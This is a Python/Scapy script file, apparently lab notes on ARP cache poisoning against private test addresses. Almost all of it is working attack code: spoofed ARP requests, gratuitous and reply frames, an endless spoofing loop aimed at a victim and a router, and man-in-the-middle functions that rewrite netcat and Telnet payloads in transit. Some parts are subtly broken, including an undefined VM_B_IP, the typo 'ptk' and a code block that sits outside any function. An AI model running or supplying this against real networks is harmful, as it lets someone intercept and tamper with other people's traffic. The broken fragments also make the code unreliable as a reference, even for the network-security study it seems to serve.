#!/usr/bin/python3

from scapy.all import *

E = Ether()
A = ARP()

pkt = E / A
sendp(pkt)


### ATTACK CODE
# arp -an
from scapy.all import *

VM_A_IP = "10.0.2.6"  # Target will poison this machine arp cache
VM_A_MAC = "08:00:27:84:5e:b9" # Target will poison this machine arp cache
VICTIM_IP = "10.0.2.99"
FAKE_MAC = "aa:bb:cc:dd:ee:ff"

print("SENDING SPOOFED ARP REQUEST.....")

ether = Ether()
ether.dst = VM_A_MAC  # Want to send to A (usually use broadcast but use unicast here because only target A)
ether.src = FAKE_MAC

arp = ARP()
arp.psrc = VICTIM_IP  # source IP
arp.hwsrc = FAKE_MAC  # source MAC
arp.pdst = VM_A_IP
arp.op = 1            # ARP request
frame = ether / arp
sendp(frame)


## ARP GRATUITOUS
VM_M_MAC = "08:00:27:77:2e:c3"

VICTIM_IP = "10.0.2.8"
FAKE_MAC = "aa:bb:cc:dd:ee:ff"

print("SENDING SPOOFED ARP GRATUITOUS MESSAGE.....")

ether = Ether()
ether.dst = "ff:ff:ff:ff:ff:ff"
ether.src = FAKE_MAC

arp = ARP()
arp.psrc = VICTIM_IP
arp.hwsrc = FAKE_MAC
arp.pdst = VICTIM_IP
arp.hwdst = "ff:ff:ff:ff:ff:ff"
arp.op = 1
frame = ether / arp
sendp(frame)

from scapy.all import *


class ARPspoofing(object):
    def start(self):
        while True:
            # send gratuitous arp request to victim
            send(
                ARP(
                    op=1,
                    psrc="10.10.111.1",
                    pdst="10.10.111.110",
                    hwsrc="02:00:95:47:03:01",
                )
            )
            # send gratuitous arp request to a random address which will go to the router
            send(
                ARP(
                    op=1,
                    psrc="10.10.111.110",
                    pdst="10.10.111.1",
                    hwsrc="02:00:95:47:03:01",
                )
            )


if __name__ == "__main__":
    spoofing = ARPspoofing()
    spoofing.start()
    

## ARP REPLY

VM_A_IP = "10.0.2.6"  # Target
VM_A_MAC = "08:00:27:84:5e:b9"
VICTIM_IP = "10.0.2.99"
FAKE_MAC = "aa:bb:cc:dd:ee:ff"

print("SENDING SPOOFED ARP REPLY MESSAGE.....")

ether = Ether()
ether.dst = VM_A_MAC
ether.src = FAKE_MAC

arp = ARP()
arp.psrc = VICTIM_IP
arp.hwsrc = FAKE_MAC
arp.pdst = VM_A_IP
arp.hwdst = VM_A_MAC
arp.op = 2
frame = ether / arp
sendp(frame)


######################ARP MITM Attack on netcat
#  nc 10.0.2.7 9090
#  nc -lv 9090


def spoof_pkt(pkt):
    if pkt[IP].src == VM_A_IP and pkt[IP].dst == VM_B_IP and pkt[TCP].payload:
        data = pkt[TCP].payload.load
        print("*** %s, length: %d" % (data, len(data)))
        newpkt = IP(pkt[IP])
        del newpkt.chksum
        del newpkt[TCP].payload
        del newpkt[TCP].chksum
        newdata = data.replace(b"kevin", b"AAAAA")  # lenght of data must be the same
        newpkt = newpkt / newdata
        send(newpkt)

    elif pkt[IP].src == VM_B_IP and pkt[IP].dst == VM_A_IP:
        newpkt = pkt[IP]
        send(newpkt)


##################### ARP MITM Attack on Telnet

data = ptk[TCP].payload.load
print("*** %s, length: %d" % (data, len(data)))
newpkt = IP(pkt[IP])
del newpkt.chksum
del newpkt[TCP].payload  # remove the payload
del newpkt[TCP].chksum

# Turn data (bytes) into list for easy processing
data_list = list(data)

# Inspect each single element
for i in range(0, len(data_list)):
    if chr(data_list[i]).isalpha():
        data_list[i] = ord("A")

# Turn list back to bytes
newdata = bytes(data_list)

# Send the new packets
send(newpkt / newdata)
